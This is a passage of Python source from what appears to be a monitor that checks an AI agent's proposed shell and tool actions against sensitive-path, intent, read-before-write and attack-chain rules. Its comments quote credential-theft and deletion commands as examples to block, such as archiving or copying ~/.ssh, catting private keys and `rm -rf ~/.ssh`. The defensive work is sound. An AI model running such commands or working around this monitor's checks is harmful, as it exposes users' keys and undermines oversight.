    git -c core.sshCommand / GIT_SSH_COMMAND 内嵌的 ssh -i <key>。

    仅当路径出现在这些命令段且不在其他命令段时放行；复合命令
    （`ssh-add ~/.ssh/id_rsa && cat ~/.ssh/id_rsa`）仍按 deny_both 拦截。
    ssh-keygen 读模式（-y/-l/改密）不在白名单内。
    """
    low = (action_detail or "").lower()
    if not any(c in low for c in ("ssh-add", "ssh ", "ssh\t", "scp ", "sftp ", "gssh_command", "git_ssh_command")):
        return False
    needle = str(raw_path or "").lower().lstrip("~/")
    if not needle:
        return False
    found = False
    prefixes = {"sudo", "doas", "command", "builtin", "exec", "nohup", "time", "env", "timeout"}
    for seg in _split_shell_segments(low):
        if needle not in seg:
            continue
        try:
            words = shlex.split(seg.strip())
        except ValueError:
            words = seg.strip().split()
        seg_ok = False
        # GIT_SSH_COMMAND="ssh -i key" 环境变量赋值
        for w in words:
            wl = w.lower()
            if wl.startswith("git_ssh_command=") or wl.startswith("git_ssh="):
                if _ssh_command_value_uses_key(w.split("=", 1)[1], needle):
                    seg_ok = True
        idx = 0
        while idx < len(words) and (
            words[idx].lower() in prefixes
            or re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", words[idx])
            or words[idx].startswith("-")
        ):
            idx += 1
        head = os.path.basename(words[idx]).lower() if idx < len(words) else ""
        if head == "ssh-add":
            seg_ok = True
        elif head in ("ssh", "scp", "sftp"):
            if _ssh_argv_uses_key(words[idx:], needle):
                seg_ok = True
        elif head == "git":
            for w in words:
                wl = w.lower()
                if wl.startswith("core.sshcommand="):
                    if _ssh_command_value_uses_key(w.split("=", 1)[1], needle):
                        seg_ok = True
        if not seg_ok:
            return False
        found = True
    return found


#: 模板文件后缀不是真实凭据文件：`.env` 规则的尾随 `\b` 在 `v` 与 `.` 之间仍构成
#: 词边界，会把 `.env.example` 当成 `.env`（2026-11 客户误报：读/写 `.env.example`
#: 模板被 deny_both 拦下）。只豁免“模板后缀”，`.env.local`/`.env.production` 等
#: 真实配置文件仍按 `.env` 拦截。
_TEMPLATE_SUFFIX_LA = r"(?!\.(?:example|template|sample|dist)(?![A-Za-z0-9_-]))"


class _SensitivePathMatcher:
    """敏感路径匹配器：与 TS heuristic.ts pathMatches 语义对齐。

    TS 在 ROOT_SENSITIVE_PATHS 里存的内联路径可能带负向先行块（如
    `/etc/ssh/ssh_host_rsa_key(?!\\.pub)`），其 pathMatches 会把 `(?!...)` 块
    原样保留当正则，其余部分转义字面量。Python 此前 re.escape 整条路径，把
    `(?!\\.pub)` 当字面文本，导致 host key 规则永不匹配（漏报）。

    这里复刻 TS 的分段逻辑：把 `(?!块)` 拆出原样保留，其余段 re.escape，
    保证双端对同一 path 字符串的匹配语义一致。
    """

    @staticmethod
    def _escape_with_lookahead(path: str) -> str:
        """把 path 拆成 lookahead 块 + 其余段，lookahead 块原样、其余段转义后拼接。"""
        parts = re.split(r"(\(\?!.*?\))", path)
        escaped = "".join(
            part if part.startswith("(?!") else re.escape(part)
            for part in parts
        )
        return escaped

    @staticmethod
    def match(path: str, text: str) -> bool:
        """边界匹配：/ 或 . 开头路径前导用 ^|空白|/|反斜杠|引号，其余用 \\b；尾随 \\b。"""
        escaped = _SensitivePathMatcher._escape_with_lookahead(path.lower())
        if path.startswith(".") or path.startswith("/"):
            return bool(
                re.search(
                    rf"(?:^|[\s/\\'\"]){escaped}{_TEMPLATE_SUFFIX_LA}\b",
                    text,
                )
            )
        return bool(re.search(
            rf"\b{escaped}{_TEMPLATE_SUFFIX_LA}\b",
            text,
        ))


def _dir_target_is_directory(text: str, dir_path: str) -> bool:
    """目录路径在 text 中是否指向「目录本身/其下全部」，而不是具体子文件。

    例：`.ssh` 在 `rm -rf ~/.ssh`、`rm -rf ~/.ssh/`、`rm -rf ~/.ssh/*` 中算目录目标；
    在 `rm -rf ~/.ssh/id_rsa` 中指向具体文件，不算 —— 应交给文件级条目
    （`.ssh/id_rsa` deny_both critical），否则目录条目的 high 会提前短路，把
    删除私钥的等级从 critical 降成 high（重复的危险命令条目删除后暴露）。
    """
    low = text.lower()
    dpath = dir_path.lower()
    for m in re.finditer(re.escape(dpath), low):
        tail = low[m.end():]
        if not tail or tail[0] in " \t\r\n'\";&|)>":
            return True
        if tail.startswith("/*") or tail.startswith("/."):
            return True  # 目录下全部（含隐藏文件）
        if tail.startswith("/"):
            rest = tail[1:]
            if not rest or rest[0] in " \t\r\n'\";&|)>":
                return True  # 尾随斜杠：目录内容
    return False


def _is_directory_delete_action(action_detail: str, dir_path: str) -> bool:
    """判断命令是否含「删除该目录/其下内容」意图（dir_del_only 目录级条目专用）。

    NEW-FP-1: 目录级 deny_write 条目（.ssh/.aws）若按普通「写/删都拦」语义，会把
    mkdir -p ~/.ssh、chmod 700 ~/.ssh、echo x >> ~/.ssh/known_hosts 等 SSH/AWS 目录
    初始化/权限收紧操作误拦（chmod/echo 均被 _is_write_operation 判写）。收紧为段级
    删除意图：仅当『含该目录路径的命令段』首词是删除类命令（rm/unlink/rmdir/删除/移除），
    才视为删目录。mkdir/chmod/echo/ssh-keygen 等一律放行。目录内文件细粒度读写由具体
    路径条目（.ssh/id_rsa、.aws/credentials deny_both）兜底，此处放行不产生凭据保护缺口。
    L1 SensitivePathChecker 使用本函数（从 L2 import），保证双端 L1/L2 语义一致。
    """
    low = action_detail.lower()
    dpath = dir_path.lower()
    # rm -rf /路径/.ssh / rm -rf "~/.ssh" / rm -rf ~/.ssh/* —— 删除命令 + 目录路径。
    # 目录路径必须指向目录本身（不是 .ssh/id_rsa 这类具体文件）。
    del_seg_re = re.compile(
        r"\b(?:rm|unlink|rmdir)\b[^&|;]*?" + re.escape(dpath), re.IGNORECASE
    )
    if del_seg_re.search(low) and _dir_target_is_directory(low, dpath):
        return True
    # 中文删除：删除 ~/.ssh / 清空 ~/.aws 目录等（删除/移除 + 目录路径）
    if re.search(r"(?:删除|移除)[^\n;|&]*?" + re.escape(dpath), low) and _dir_target_is_directory(low, dpath):
        return True
    # 段首删除命令（rm -rf ~/.ssh 里 rm 在段首）兜底：整条含删除命令且含目录路径
    for seg in _split_shell_segments(low):
        fw = seg.strip().split()[0] if seg.strip().split() else ""
        if fw in ("rm", "unlink", "rmdir") and _dir_target_is_directory(seg, dpath):
            return True
    return False


def _is_archive_read_of_dir(action_detail: str, dir_path: str) -> bool:
    """判断命令是否把该目录作为「归档/复制读源」整包读取（绕过文件级凭据条目）。

    攻击面：`tar -czf out.gz ~/.ssh`、`cp -r ~/.ssh /tmp/`、`zip -r out.zip ~/.ssh`、
    `rsync -a ~/.ssh /tmp/` 等，把 deny_write 目录级条目（.ssh/.aws）作为读源
    一次性打包/复制走全部内容（含私钥/凭据）。命令文本只出现目录路径、无具体
    凭据文件名，文件级 deny_both 条目兜不住 → 必须在目录级拦截。

    只认「目录是读源」的三种归档/复制命令段（首词 tar/zip/cp/rsync），并排除
    「目录是写目标」的形态（tar -x 解压到目录、cp 目标位、rsync 目标位），
    避免误拦 ssh-keygen/ssh-copy-id/解压恢复等正常初始化操作。
    """
    low = action_detail.lower()
    dpath = dir_path.lower()
    for seg in _split_shell_segments(low):
        seg = seg.strip()
        if not seg or not _dir_target_is_directory(seg, dpath):
            continue
        parts = seg.split()
        fw = parts[0] if parts else ""
        if fw == "zip":
            # zip 只打包（unzip 才是解压），目录参数恒为读源
            return True
        if fw == "tar":
            # -x/--extract 是解压到目录（写目标），其余（-c 打包 / -t 列出 / 默认）读源
            if re.search(r"(?:^|\s)-[a-zA-Z]*x|--extract", seg):
                continue
            return True
        if fw in ("cp", "rsync"):
            # 目录是第一个路径参数 = 源（读源）；第二个及之后 = 目标（写目标）。
            # 提取按序路径，看 dpath 是否出现在源位（非首词之后的首个路径 token）。
            seg_paths = re.findall(r"[/~][^\s;|&><'\"]*", seg)
            if seg_paths and _dir_target_is_directory(seg_paths[0], dpath):
                return True
    return False


def _sensitive_ask_reason(sp) -> str:
    """敏感路径条目被 Console 标记 Ask 时的说明；未标记返回空。"""
    if not getattr(sp, "ask_on_match", False):
        return ""
    return f"规则「{getattr(sp, 'desc', '') or getattr(sp, 'path', '')}」已标记为命中后建议询问用户"



def is_ask_formal_property(property_id: str) -> bool:
    """形式化性质/模型检测规则/跨会话组合链是否标记为命中后建议询问用户。"""
    if not property_id:
        return False
    try:
        from ..rules_loader import load_l2, load_mc
        l2 = load_l2()
        if property_id in set(l2.get("ask_formal_properties") or []):
            return True
        for c in ((l2.get("combo_chains") or {}).get("chains") or []):
            if c.get("ask_on_match") and property_id == f"cross-{c.get('id', '')}":
                return True
        for r in (load_mc().get("rules") or []):
            if r.get("ask_on_match") and property_id == str(r.get("id", "")):
                return True
    except Exception:
        return False
    return False

class LogicRulesChecker:
    """逻辑规则检测器（从 OSProfile 获取敏感路径和关键词）

    热生效：sensitive_path / intent / password / user_deletion 检查时，若存在
    runtime_config，按其 enabled 规则集覆盖（用户在 console 关闭某条 L2 规则
    后立即生效）。runtime_config 缺失时回退 profile/模块常量默认。
    """

    def __init__(
        self,
        profile: "OSProfile",
        agent_ext: "AgentExtensions | None" = None,
    ):
        self._profile = profile
        self._agent_ext = agent_ext

    def _get_sensitive_paths(self):
        """runtime_config 启用敏感路径（热更新） > profile 默认；
        末尾追加 agent_ext.extra_sensitive_paths（如有）。

        runtime_config 返回 dict 形态；转为 SensitivePath dataclass 以复用循环体。
        """
        base_paths: list = self._profile.sensitive_paths
        try:
            from ..infra.runtime_config import get_enabled_l2_sensitive_paths_or_default, load_runtime_config
            # 传入当前 profile 的 os_type：runtime 覆盖按平台隔离（Windows 无
            # 条目时回退 WindowsProfile 默认，不再沿用 Linux 敏感路径规则）。
            enabled = get_enabled_l2_sensitive_paths_or_default(
                load_runtime_config(),
                getattr(self._profile, "os_type", ""),
            )
            if enabled:
                    from ..profiles.base import SensitivePath
                    # NEW-FP-1: runtime overlay 是用户 stdout 保存的旧数据，.ssh/.aws 目录级
                    # 条目没有 dir_del_only 标记（dir_del_only 是本次新增语义字段）。若仅按
                    # runtime 构造，老 runtime 会丢失该语义 → 目录级条目退化回「写/删都拦」，
                    # mkdir/chmod 初始化被误拦。缺省取 profile 同名条目的 dir_del_only 补齐。
                    _profile_dir_del: dict[str, bool] = {
                        getattr(sp, "path", ""): getattr(sp, "dir_del_only", False)
                        for sp in self._profile.sensitive_paths
                    }
                    base_paths = [
                        SensitivePath(
                            path=r["path"], risk_level=r["risk_level"], desc=r["desc"],
                            credential=r.get("credential", False),
                            read_only=r.get("read_only", False),
                            deny_mode=r.get("deny_mode", ""),
                            dir_del_only=r.get("dir_del_only", _profile_dir_del.get(r["path"], False)),
                            ask_on_match=bool(r.get("ask_on_match", False)),
                            rule_id=str(r.get("id", "") or ""),
                        )
                        for r in enabled
                    ]
        except Exception:
            pass

        # agent 专属敏感路径追加在后（通用规则先匹配命中即短路）
        if self._agent_ext and self._agent_ext.extra_sensitive_paths:
            base_paths = base_paths + self._agent_ext.extra_sensitive_paths
        return base_paths

    def _get_intent_patterns(self):
        """runtime_config 启用意图偏离模式（热更新） > profile 默认。"""
        try:
            from ..infra.runtime_config import get_enabled_l2_intent_patterns_or_default, load_runtime_config
            # 意图模式含平台特有动作词（Windows 的 del/rmdir/reg delete），
            # 必须按平台取，否则 Windows 上会拿 Linux 动作词误判。
            enabled = get_enabled_l2_intent_patterns_or_default(
                load_runtime_config(),
                getattr(self._profile, "os_type", ""),
            )
            if enabled:
                    from ..profiles.base import IntentDeviationPattern
                    # 旧 runtime config（本次改动前生成）没有 allow_if_write_intent
                    # 字段：按 reason 回填 profile 默认值，否则老配置会让新豁免失效。
                    default_flags = {
                        p.reason: p.allow_if_write_intent
                        for p in self._profile.intent_deviation_patterns
                    }
                    return [
                        IntentDeviationPattern(
                            intent_keywords=r["intent_keywords"],
                            dangerous_actions=r["dangerous_actions"],
                            reason=r["reason"],
                            allow_if_write_intent=bool(
                                r.get("allow_if_write_intent", default_flags.get(r["reason"], False))
                            ),
                            ask_on_match=bool(r.get("ask_on_match", False)),
                        )
                        for r in enabled
                    ]
        except Exception:
            pass
        return self._profile.intent_deviation_patterns

    def _get_password_rule_dicts(self):
        """密码修改规则完整条目（含 ask_on_match），供判定后打 Ask 标签。"""
        try:
            from ..infra.runtime_config import has_runtime_config, get_enabled_l2_password_rules, load_runtime_config
            if has_runtime_config():
                rules = get_enabled_l2_password_rules(load_runtime_config())
                if rules:
                    return rules
        except Exception:
            pass
        return [dict(r) for r in PASSWORD_MODIFY_RULES]

    def _get_user_deletion_rule_dicts(self):
        """用户/组删除规则完整条目（含 ask_on_match）。"""
        try:
            from ..infra.runtime_config import has_runtime_config, get_enabled_l2_user_deletion_rules, load_runtime_config
            if has_runtime_config():
                rules = get_enabled_l2_user_deletion_rules(load_runtime_config())
                if rules:
                    return rules
        except Exception:
            pass
        return [dict(r) for r in USER_DELETION_RULES]

    def _get_password_patterns(self):
        """runtime_config 启用密码修改模式（热更新） > 模块常量默认。"""
        try:
            from ..infra.runtime_config import has_runtime_config, get_enabled_l2_password_patterns_or_default, load_runtime_config
            if has_runtime_config():
                enabled = get_enabled_l2_password_patterns_or_default(load_runtime_config())
                if enabled:
                    return enabled
        except Exception:
            pass
        return PASSWORD_MODIFY_PATTERNS

    def _get_user_deletion_patterns(self):
        """runtime_config 启用用户删除模式（热更新） > 模块常量默认。"""
        try:
            from ..infra.runtime_config import has_runtime_config, get_enabled_l2_user_deletion_patterns_or_default, load_runtime_config
            if has_runtime_config():
                enabled = get_enabled_l2_user_deletion_patterns_or_default(load_runtime_config())
                if enabled:
                    return enabled
        except Exception:
            pass
        return USER_DELETION_PATTERNS

    def check(
        self,
        prompt_session: str,
        action_history: list[dict[str, object]],
        a_next: dict[str, str],
        reason: str,
        cwd: str = "",
        prompt_history: list[dict[str, object]] | None = None,
        session_history: list[dict[str, object]] | None = None,
    ) -> LogicRuleResult:
        """
        执行逻辑规则检测。

        Args:
            prompt_session: 用户输入的原始 prompt
            action_history: 历史动作序列
            a_next: 下一步动作
            reason: 执行该动作的理由
            cwd: 当前工作目录（用于间接文件访问检测）
            prompt_history: 完整的交错历史 prompt（可选）。每个元素形如
                {"text": ...} 或 {"text": ..., "actions": [...]}，按时间序。
                用于意图一致性检测，避免会话中"continue"等最近词覆盖初始意图。

        Returns:
            LogicRuleResult: 检测结果
        """
        # 同形字归一化（confusable_evasion）：L2 只看命令与路径，折叠后所有 L2
        # 规则统一用归一化文本匹配。只动 a_next 的 action_type/action_detail，
        # 不碰 prompt_session / reason / 文件内容；折叠幂等，直接调下方授权方法
        # 时它们内部还会再折叠一次，两处同时存在不冲突。
        from .confusable_analyzer import fold_confusables

        folded_detail, detail_chars = fold_confusables(
            str(a_next.get("action_detail", "") or "")
        )
        folded_type, type_chars = fold_confusables(
            str(a_next.get("action_type", "") or "")
        )
        if detail_chars or type_chars:
            a_next = {**a_next, "action_type": folded_type, "action_detail": folded_detail}

        # 1. read_before_write 原则
        rbw_result = self._check_read_before_write(action_history, a_next, reason, cwd=cwd)
        if rbw_result.hit:
            return rbw_result

        # 2. 意图一致性检测
        intent_result = self._check_intent_consistency(
            prompt_session, a_next, prompt_history, action_history, cwd=cwd,
            session_history=session_history,
        )
        if intent_result.hit:
            return intent_result

        # 注：敏感路径访问检测 / 危险操作模式检测 / 横向移动检测 已搬至 L1
        # (HeuristicDetector 的 SensitivePathChecker / DangerousPatternChecker /
        #  LateralMovementChecker)，此处不再调用。本方法仅保留需要 action_history
        # 或 prompt_session / cwd 的 L2 规则。

        # 2.5 awk/sed 副作用确定性检测（issue #6）：不能只依赖 L3 LLM
        awk_sed_result = self._check_awk_sed_side_effect(a_next)
        if awk_sed_result.hit:
            return awk_sed_result

        # 3. 间接文件访问检测 — 内联脚本通过目录遍历动态发现并读写文件
        # 不再用调用方 cwd 做服务端文件系统探测（issue #159）
        indirect_result = self._check_indirect_file_access(a_next, cwd=cwd)
        if indirect_result.hit:
            return indirect_result

        # 4. 密码修改授权检测
        consent_result = self._check_password_consent(action_history, a_next)
        if consent_result.hit:
            return consent_result

        # 5. 用户/组删除授权检测
        user_del_result = self._check_user_deletion_consent(action_history, a_next)
        if user_del_result.hit:
            return user_del_result

        # 6. 提权检测（原死代码，启用；放最后，不抢已有规则优先级）
        priv_result = self._check_privilege_escalation(action_history, a_next, cwd=cwd)
        if priv_result.hit:
            return priv_result

        # 7. 组合攻击链检测（combo_chain）：历史动作 + 当前动作按 kill chain 顺序
        #    组合（LISTEN→EXEC→SCAN→CRED 等）→ 拦截。单步无害，组合成链才是攻击。
        combo_result = self._check_combo_chain(action_history, a_next)
        if combo_result.hit:
            return combo_result

        return LogicRuleResult(hit=False)

    def _check_combo_chain(
        self, action_history: list[dict[str, object]], a_next: dict[str, str]
    ) -> LogicRuleResult:
        """组合攻击链检测：跨动作按 kill chain 阶段顺序组合即拦截。

        参考 ChainWatch 六阶段 MCP kill chain（arXiv 2607.19432）+ 玄武实验室
        Hermes 案例（Flask 监听 → /exec 执行 → 端口扫描 → known_hosts 凭据访问）。

        方法：
        1. 对 action_history 每个动作 + a_next 匹配阶段 pattern（LISTEN/EXEC/
           SCAN/CRED/EXFIL），得阶段标签序列。
        2. 对 l2_rules.json 每条链定义做**子序列匹配**（阶段按顺序出现即可，
           不必连续）：若 a_next 的动作补全了一条链（命中 ≥ min_stages 个阶段），
           则拦截——单步无害（只建服务/只扫描）不会触发，组合成链才触发。

        fail-closed：阶段 pattern 是特征匹配，命中链即拦，宁可多拦不可漏。
        """
        action_detail = a_next.get("action_detail", "")
        # 内联脚本命令（python -c 等）：代码内容是字符串字面量，阶段词可能只是
        # 文本（print("subprocess")），交 inline-analyzer 专门管，不在此组合判定。
        if self._INLINE_SCRIPT_RE.search(action_detail):
            return LogicRuleResult(hit=False)

        # 动作序列：历史动作（按时间序）+ 当前动作
        details: list[str] = []
        for action in action_history:
            d = str(action.get("action_detail", ""))
            if d:
                details.append(d)
        details.append(action_detail)

        # 阶段标签序列：每个动作命中哪些阶段（一个动作可命中多阶段）
        seq: list[frozenset[str]] = [_combo_stage_hits(d) for d in details]

        # 子序列匹配每条链：阶段按顺序在动作序列中出现
        for chain in _COMBO_CHAINS:
            chain_stages = chain.get("stages", [])
            min_stages = chain.get("min_stages", len(chain_stages))
            if not chain_stages or min_stages <= 0:
                continue
            # 子序列 NFA 状态推进（issue #50）：维护可达进度集合，每个动作可同时消耗
            # 多个连续阶段（如 `flask run & bash -c 'id'` 同命中 LISTEN+EXEC）。
            states = {0}
            n_stages = len(chain_stages)
            for hits in seq:
                next_states = set(states)
                for cur in list(states):
                    k = cur
                    while k < n_stages and chain_stages[k] in hits:
                        k += 1
                        next_states.add(k)
                states = next_states
                if max(states) >= min_stages:
                    break
            if max(states) >= min_stages:
                ask_reason = ""
                if chain.get("ask_on_match"):
                    ask_reason = f"规则「{chain.get('reason','检测到组合攻击链')}」已标记为命中后建议询问用户"
                return LogicRuleResult(
                    hit=True,
                    violated_rule=str(chain.get("id", "combo_chain")),
                    risk_level=str(chain.get("risk_level", "high")),
                    reason=str(chain.get("reason", "检测到组合攻击链")),
                    risk_type="combo_chain",
                    ask_reason=ask_reason,
                )

        return LogicRuleResult(hit=False)

    def _check_read_before_write(
        self,
        action_history: list[dict[str, object]],
        a_next: dict[str, str],
        reason: str = "",
        cwd: str = "",
    ) -> LogicRuleResult:
        write_keywords = self._profile.write_keywords
        read_keywords = self._profile.read_keywords

        # raw 用于路径提取（保留大小写）；lower 仅用于关键词/命令匹配。
        action_detail_raw = a_next.get("action_detail", "")
        # shell 注释是数据，不是动作（对齐 TS runLogicCheck 入口的
        # stripShellComments；此前 Python RBW 未剥注释，`cp a b # /etc/hosts`
        # 的注释路径旁路成写目标导致误报）。
        action_detail_raw = strip_shell_comments(str(action_detail_raw))
        # heredoc 正文是数据（非解释器）：「写目标/重定向/段解析」都不看正文。
        # 2026-11 鸿蒙实测：`cat > make_data.py <<'PY'` 正文里 Python 的
        # `base = "/storage/.../核对"` 被当成「写文件 核对」→ RBW 误报。
        # 解释器 heredoc（`bash <<EOF` / `python <<'PY'`）正文会执行，不剥。
        action_detail_raw = _strip_heredoc_body(action_detail_raw)
        # 非 shell 解释器 heredoc（python3 - <<'EOF' 等）：正文是代码，不是 shell。
        # RBW 的 shell 重定向/段解析只看剥离正文后的 shell 文本；脚本真实写目标
        # 由 _inline_script_write_targets 单独提取。修复 2026-12 误报：
        # `if draw.textlength(...) > maxw` 被当重定向、`REG = "/usr/share/fonts/..."`
        # 被当写目标 → read_before_write 误拦 PPT 预览渲染脚本。
        shell_detail_raw, heredoc_scripts = _split_non_shell_heredocs(action_detail_raw)
        inline_write_targets: list[str] = []
        for _script_code in heredoc_scripts:
            inline_write_targets.extend(_inline_script_write_targets(_script_code))
        inline_write_targets = list(dict.fromkeys(inline_write_targets))
        action_detail = shell_detail_raw.lower()
        action_type = a_next.get("action_type", "").lower()

        # 豁免非文件类工具前缀（仅通用基线，与 EXCLUDED_PREFIXES 一致）。
        # memory-/skill-manager-/mailbox-/app- 是数据/编排/通信工具，read_before_write 对其无意义，
        # 且工具名含 remove/update（memory-removeMemory/memory-updateUserPortrait）会命中 WRITE_KEYWORDS
        # 子串 → 误判为写。L2 层独立豁免，不再仅依赖 coordinator opendesk 白名单。
        # 不含 skill-（任意能力，coordinator 故意保留 L3）、todomgr-/planning-（opendesk 专属命名空间，
        # 经 opendesk/rules.json builtin_safe_action_types 在 coordinator 层豁免 L2+L3，不到 L2）。
        # mailbox-sendEmail/replyEmail 的外传风险由 L3 LLM 管，不归 L2 read_before_write。
        if any(action_type.startswith(p) for p in _NON_WRITE_TOOL_PREFIXES):
            return LogicRuleResult(hit=False)

        transfer = file_transfer(a_next)
        # 排除非写入类工具（filemgr 只读三件套 + 通用只读名）。
        # 只查 action_type（工具名），不查 action_detail 子串——否则复合命令里出现
        # "cat"/"head"/"tail" 等读命令词，整条命令被误当非写豁免（如 `echo x > /tmp/f; cat /tmp/g`
        # 含 "cat" 子串 → 命中豁免 → read_before_write 被跳过）。读命令的路径过滤由下方
        # exclude_paths（按命令段首词识别）处理，不靠这里的子串豁免。
        non_write_tools = {
            "ask_user_question", "glob", "grep", "list_dir", "count_text_length", "search",
            # filemgr 只读三件套（globfiles 在 platform_traits.safe_action_types 提前放行，此处兜底）
            "filemgr-globfiles", "filemgr-readfile", "filemgr-grepfiles",
            # 通用只读工具名
            "read", "read_file", "file_read", "head", "tail", "cat",
        }
        if not transfer and any(t in action_type for t in non_write_tools):
            return LogicRuleResult(hit=False)

        # 豁免：系统伪文件系统写入。「读前写后」针对普通文件内容，sysfs/procfs/devfs/tracefs
        # 的写入是控制面动作（trace_marker 打点、/proc/self/... 调参），不存在「先读内容再覆写」
        # 的语义。真机实测（鸿蒙 PC，2026-10）：定向 syscall 实时研判把 trace_marker 判 high
        # 并真拦，被跟的 agent 卡死。
        # 注：本豁免只针对路径本身；`file_write` 覆写普通文件仍按 RBW 守护（tests/cases/logic-30）。

        # 写判定按工具类型分流：
        # - bash/executebash/terminal-executebash：同时匹配 action_type + action_detail
        #   （要抓 `echo > file` 重定向、shell 命令里的 rm/cp 等写意图），并补充
        #   _is_write_operation 统一判定（重定向/sed -i/rm 命令词边界）。
        # - 其他工具：只匹配 action_type，不看 action_detail 内容，**也不 fallback 调
        #   _is_write_operation**。理由：_is_write_operation 第一行对所有工具检查
        #   `kw in action_detail`，会让 filemgr-editfile 的 oldString/newString 内容含
        #   "update"/"delete"/"replace" 时误判为写（Bug2）。非 bash 工具的写意图只能从
        #   工具名体现（filemgr-writefile/editfile/searchreplace，含 write/edit/replace）；
        #   参数内容里的"更新""移除"是业务语义不是文件写语义。
        is_bash_like = action_type in ("bash", "executebash", "terminal-executebash")
        if is_bash_like:
            is_write = any(kw in action_type or kw in action_detail for kw in write_keywords)
            # 内联解释器脚本里的真实写调用（open(...,'w') / .save(...)）也是写
            if not is_write and inline_write_targets:
                is_write = True
            # 补充检测 shell 重定向写入（>、>>）、rm/cp 命令词边界、sed -i
            # 使用 _is_write_operation 统一判定，与 _check_sensitive_path_access 对齐
            if not is_write:
                is_write = _is_write_operation(action_type, action_detail, self._profile.write_keywords, self._profile)
        else:
            is_write = bool(transfer) or any(kw in action_type for kw in write_keywords)

        # tar 创建归档是写操作（写 -f 指定的归档文件），但 tar 不在通用写命令集里。
        # 只认 create 模式；解压/列表（-x/-t）是读。写目标由下方 per-segment 的
        # tar 分支只取 -f，避免把 -C 源目录当写目标。
        if not is_write and re.search(r"\btar\b", action_detail) and re.search(
            r"(?:^|\s)(?:-[a-zA-Z]*c[a-zA-Z]*|--create)\b", action_detail
        ):
            is_write = True

        if not is_write:
            return LogicRuleResult(hit=False)

        # 删除/安全命令复合（无真正写命令）不触发 read_before_write。
        # read_before_write 的语义是「写文件前先读内容」，对删除不适用——删除不需要读
        # 文件字节，且删除的元数据预检（rm -rf /etc 等敏感路径、递归）由 L1 命令模式负责
        # （/tmp 清理 L1 判定安全放行，rm -rf /etc L1 拦截）。这是「rm 豁免狭义读内容」而非
        # 「跳过 RBW」——广义元数据预检仍由 L1 完成。
        # 判定：命令链中没有任何「写命令段」即跳过。写命令段 = 段首词是写命令
        # （cp/mv/install/tee/dd/truncate/mkfs/sed -i）或该段含真实重定向写。
        # 注意：chmod/chown 不在此列——它们改元数据（权限/属主）不改文件内容，
        # 「写前先读」对它们无意义，`chmod 644 /tmp/已有未读` 不应误报。
        # chmod/chown 的危险形态（chmod 777/u+s/4755 等提权、chmod /敏感路径）由 L1 专门模式
        # 和 sensitive_path 检测负责（_WRITE_COMMAND_RES 仍保留 chmod/chown 供敏感路径写判定）。
        # 这样 `rm ... && echo done`（删除 + 安全 echo）豁免，`rm /a && echo x > /b`（含重定向写）仍走 rbw，
        # `chmod 644 /tmp/x`（普通权限）豁免，`chmod u+s /tmp/x`（提权）由 L1 拦。
        if action_type in ("bash", "executebash", "terminal-executebash"):
            detail_no_compare = re.sub(r"<=>|>=|<=|<>|=>", " ", action_detail)
            detail_no_devnull = _DEVNULL_REDIRECT_RE.sub("", detail_no_compare)
            # 先摘「> '引号路径'」为裸路径（支持引号包裹的重定向目标），再剥剩余引号内容，
            # 与 _is_write_operation 的重定向判定保持一致（避免两处漂移）。
            detail_unquoted_redirect = re.sub(
                r">{1,2}\s*(['\"])([~./][^'\"]+)\1",
                lambda m: ">" + m.group(2),
                detail_no_devnull,
            )
            detail_no_quotes = re.sub(r"'[^']*'|\"[^\"]*\"", "", detail_unquoted_redirect)
            # 排除代码符号里的 >：`/>`（XML 闭合）、`->`（类型注解）、`=>`（箭头）。
            # 2026-11 实测：python heredoc 里 `<a:alpha val="100"/>` 剥引号后剩
            # `val=/>`，被当重定向写 → read_before_write 误判。
            has_redirect_write = bool(
                re.search(r"(?<![/\-=>])>{1,2}\s*(?!&)\S", detail_no_quotes)
            )
            has_write_seg = has_redirect_write or bool(inline_write_targets)
            if not has_write_seg:
                for seg in _split_shell_segments(action_detail):
                    seg = seg.strip()
                    if not seg:
                        continue
                    fw = seg.split()[0].lower() if seg.split() else ""
                    if fw in _WRITE_CMDS or SED_INPLACE_RE.search(seg):
                        has_write_seg = True
                        break
                    # awk print>file / sed w 等副作用也属写段（issue #6）
                    if fw in _AWK_SED_HEADS and "write" in _awk_sed_segment_effects(seg):
                        has_write_seg = True
                        break
                    # tar 创建归档（-c/--create + -f）也是写；解压/列表是读。
                    if fw == "tar" and re.search(
                        r"(?:^|\s)(?:-[a-zA-Z]*c[a-zA-Z]*|--create)\b", seg
                    ) and re.search(
                        r"(?:^|\s)(?:-[a-zA-Z]*f[a-zA-Z]*|--file)(?:=|\s+)\S+", seg
                    ):
                        has_write_seg = True
                        break
                    # wget/curl + -O/-o/--output 下载写入（无 > 重定向，需单独识别）
                    # NEW-FP-N: -o /dev/null / --output=/dev/null 是丢弃响应体只测状态码，
                    # 非真实写文件（类似 NEW-FP-C 的 - 值 stdout 排除），应排除。
                    if fw in ("wget", "curl") and (
                        re.search(r"\s(?:-O|--output-document|--output)(?:=|\s|$)", seg, re.IGNORECASE)
                        or re.search(r"\s-O\S", seg)
                    ):
                        is_devnull_out = re.search(
                            r"\s(?:-O|--output-document|--output)\s*/dev/null(?:\s|$)", seg, re.IGNORECASE
                        ) or re.search(
                            r"\s(?:-O|--output-document|--output)=/dev/null(?:\s|$)", seg, re.IGNORECASE
                        )
                        if not is_devnull_out:
                            has_write_seg = True
                            break
                    # rsync 同步写 dest（非 --list-only/--dry-run/-n 只读模式）
                    if fw == "rsync" and not (
                        re.search(r"--list-only|--dry-run", seg)
                        or re.search(r"(?<![a-zA-Z])-n(?![a-zA-Z])", seg)
                    ):
                        has_write_seg = True
                        break
            if not has_write_seg:
                return LogicRuleResult(hit=False)

        # 提取 a_next 中涉及的文件路径，过滤掉非写目标的参数路径。
        # - cd 是目录切换不是写操作，cd /path 的 /path 不应作为写目标（否则
        #   `cd /敏感路径 && ls` 被误判为对该路径写入）。
        # - 读命令（cat/head/tail/grep/find/less/more/wc/cut 等 READ_ONLY_COMMANDS）的文件
        #   参数是读取目标不是写目标，`echo x > /tmp/t1; cat /tmp/t2` 里 t2 是 cat 的读目标
        #   却会被 extract_file_paths 当写目标提取 → read_before_write 误报（Bug5）。过滤之。
        # - 写命令的源文件参数（cp/mv/install 的首个路径参数）是读取目标不是写目标，
        #   `cp /src /dst` 里 /src 是读目标不是写目标 → 误报。过滤首个路径参数。
        # - dd 的 if=/path 是输入源（读目标），of=/path 才是输出目标（写目标）。
        #   `dd if=/dev/zero of=/tmp/x` 里 if= 的 /dev/zero 是读源，必须排除，否则误报；
